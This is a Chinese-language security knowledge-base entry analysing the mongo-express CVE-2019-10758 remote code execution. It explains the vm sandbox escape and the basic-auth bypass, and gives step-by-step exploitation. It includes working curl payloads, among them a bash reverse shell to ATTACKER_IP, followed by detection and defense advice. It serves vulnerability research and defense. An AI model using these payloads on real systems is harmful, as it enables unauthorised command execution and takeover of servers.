---
id: web-nodejs-mongo-express-tobson-vm-sandbox-escape-rce
title: mongo-express CVE-2019-10758：/checkValid 的 document 参数进 toBSON 原生 vm eval，constructor.constructor 逃逸后 child_process 命令执行
type: scenario
domain: web
path: web/nodejs
technique: mongo-express-tobson-vm-eval-sandbox-escape-rce
tags:
- mongo-express
- nodejs
- rce
- vm-sandbox-escape
- eval-injection
- bson
- constructor-constructor
- default-credentials
- unauthenticated
cve:
- CVE-2019-10758
severity: critical
confidence: high
status: verified
created: '2026-12-14'
updated: '2026-12-14'
verification:
  verified_by: V1229
  verified_at: '2026-12-14T07:29:34+08:00'
  notes: 已对照原文全文与全部9张图片核对；checkValid入口、toBSON vm sink、basic auth与CLI启动认证差异、addIndex备选入口、0.54.0修复均一致；修正Node版本表述一处
url: /docs/web/nodejs/web-nodejs-mongo-express-tobson-vm-sandbox-escape-rce/
draft: false
kb_aliases:
- mongo-express RCE
- CVE-2019-10758
- toBSON vm 沙箱逃逸
- /checkValid 命令执行
- mongo-express checkValid RCE
- mongo-express addIndex toBSON 注入
---

## 一句话结论

mongo-express 0.54.0 之前的 `/checkValid` 接口把请求体 `document` 参数交给 `toBSON`，后者把字符串拼接进 `eval` 后放入原生 `vm` 沙箱执行；用 `this.constructor.constructor("return process")()` 逃逸取宿主 `process`，再经 `mainModule.require("child_process")` 即可执行系统命令，且当服务以 CLI `-u/-p` 方式启动连接数据库时 Web 端不启用 basic auth，攻击者无需任何凭据即可利用。

## 原理

- **入口与数据流**：`lib/router.js` 把 `POST /checkValid` 绑定到 `lib/routes/document.js` 的 `checkValid`，其第一行取 `req.body.document` 并调用 `bson.toBSON(doc)`；请求体由 `bodyParser.urlencoded` 解析，`document` 参数完全由请求方控制。
- **sink**：`toBSON` 先做两次正则替换（`ISODate(` 补 `new`、`Binary("...")` 转 base64 Buffer），然后把输入拼进 `vm.runInNewContext('doc = eval((' + string + '));', sandbox)`。原生 `vm` 不是安全边界：沙箱脚本顶层的 `this` 指向宿主创建的对象，`this.constructor` 是宿主 `Object`、`this.constructor.constructor` 是宿主 `Function`，`Function("return process")()` 因此能取回宿主 `process`；再经 `process.mainModule.require("child_process")` 加载命令执行模块。沙箱全局没有 `process`/`require` 并不构成防护。
- **回显方式**：`checkValid` 用 try/catch 包住 `toBSON`，成功返回 `Valid`、异常返回 `Invalid`，命令输出本身不回显，因此响应只是一个布尔 oracle；验证命令执行需要用带外方式（反弹 shell、写文件、DNS/HTTP 外连）。
- **认证配置差异（关键利用面）**：默认 `config.useBasicAuth = true`，router 据此绑定 `basicAuth(config.basicAuth.username, config.basicAuth.password)`，默认凭据为 `admin:pass`；但只要启动时传入 `-u/-p`（用于连接带认证的 MongoDB），程序就把 `config.useBasicAuth` 置为 `false`，`basicAuth` 中间件不再绑定，所有 Web 接口（含 `/checkValid`）无需 `Authorization` 头即可访问。实际部署中“CLI 指定数据库账号密码”的方式很常见，所以未授权可达是常态而非例外。
- **同根因的其他入口**：向 MongoDB 传值的接口（如 `POST /db/:db/addIndex/:collection` 的 `index` 参数）同样走 `toBSON`，但需要数据库与集合已存在；多数实例存在 `local` 库与 `startup_log` 集合，可作为备选入口，只是不如 `/checkValid` 直接。
- **修复**：0.54.0 删除 `lib/bson.js` 对 `vm` 的依赖，改用 `mongodb-query-parser` 与 `mongodb-extended-json` 解析，不再执行任意 JS。

## 触发条件

- mongo-express 版本低于 0.54.0（0.54.0 修复，原文标记）。
- 服务端口可从网络访问，`POST /checkValid` 路由可达。
- 认证形态二选一：服务以 `-u/-p` 启动（`useBasicAuth=false`）时无需任何凭据；否则需通过 basic auth，默认口令 `admin:pass` 仍是常见入口（配置未改）。
- 请求体以 `application/x-www-form-urlencoded` 提交 `document` 参数。
- 命令以 Node 进程权限执行；无回显，需要带外通道确认结果。

## 利用步骤

1. 探测目标是否为 mongo-express（页面特征、静态资源、`/checkValid` 行为）。先不带 `Authorization` 头直接 POST；返回 401 `Unauthorized` 说明启用了 basic auth，先试默认 `admin:pass`。
2. 构造逃逸载荷：`this.constructor.constructor("return process")().mainModule.require("child_process").execSync("<命令>")`，作为 `document` 参数 urlencoded 提交。
3. 观察响应：`Valid` 表示载荷执行且未抛异常，`Invalid` 表示命令失败或载荷报错（如命令不存在），可据此做布尔判断。
4. 命令输出不回显，改用反弹 shell（`bash -i >& /dev/tcp/IP/PORT 0>&1`）或 `curl`/DNS 外带验证并获取结果。
5. 若 `/checkValid` 不可用，尝试 `POST /db/local/addIndex/startup_log`，把同一载荷放进 `index` 参数（要求 `local.startup_log` 存在）。
6. 拿壳后读取 mongo-express 配置（数据库连接串、basic auth 口令）并评估 MongoDB 数据面影响。

## PoC

最小验证（默认口令形态；`YWRtaW46cGFzcw==` 为 `admin:pass` 的 base64）：

```bash
curl 'http://target:8081/checkValid' -H 'Authorization: Basic YWRtaW46cGFzcw==' \
  --data 'document=this.constructor.constructor("return process")().mainModule.require("child_process").execSync("id")'
```

`-u/-p` 启动（Web 无认证）形态去掉 `Authorization` 头即可。

反弹 shell 形态（无回显时）：

```bash
curl 'http://target:8081/checkValid' \
  --data 'document=this.constructor.constructor("return process")().mainModule.require("child_process").execSync("bash -i >& /dev/tcp/ATTACKER_IP/4444 0>&1")'
```

说明：`execSync` 命令失败会抛异常使响应变为 `Invalid`，可先用 `id`、`touch /tmp/x` 等稳定命令校准；`process.mainModule` 依赖 CommonJS 入口，原文 PoC 在该环境下验证通过。

## 变体与关联

- **变体（入口）**：`addIndex` 等向 MongoDB 传值的接口同样进入 `toBSON`，前置条件是目标库/集合存在（`local.startup_log` 常存在）；适合 `/checkValid` 被单独关闭或加防护时改走。
- **变体（认证）**：basic auth 口令非默认时，本链退化为“先获取 Web 凭据”；或先攻陷 MongoDB 连接凭据再走 CLI 启动形态。
- 关联：[[binary-pwn-sandbox-escape-nodejs-vm-constructor-constructor]]（本链使用的原生 vm 逃逸原语）、[[web-nodejs-ssji-eval-function-command-execution]]（eval/Function 注入通用链）、[[web-nodejs-yapi-mock-script-vm-rce]]（另一应用同原语入口）、[[web-nodejs-child-process-exec-keyword-waf-spawn-bypass]]（`execSync` 关键字被拦截时换 `spawnSync` 等等价 API）。
- 边界：0.54.0 起改用查询解析器，不再有该 eval sink；Node 新版 ESM 入口下 `process.mainModule` 可能不可用，需换能力放大路径。

## 检测与防御

- **升级**：升级到 0.54.0 及以上；无法升级时禁止对公网暴露 mongo-express，置于内网/认证网关之后。
- **认证**：修改默认 `admin:pass`；不要用 `-u/-p` 启动方式暴露 Web 端（该方式会关闭 basic auth），改用配置文件或环境变量传递 MongoDB 凭据。
- **检测请求特征**：`POST /checkValid` 的 `document`（及 `addIndex` 的 `index`）中出现 `constructor`、`process`、`mainModule`、`require`、`child_process`、`eval` 等特征；大量 `Valid`/`Invalid` 交替响应也值得告警。
- **主机侧**：监控 Node 进程派生的异常子进程（`bash -c`、`nc`、`curl`）与出站连接；mongo-express 以低权限用户运行并限制出网。
- **响应**：发现后排查同时间段请求日志、Node 子进程与文件落地，轮换数据库与 Web 凭据。
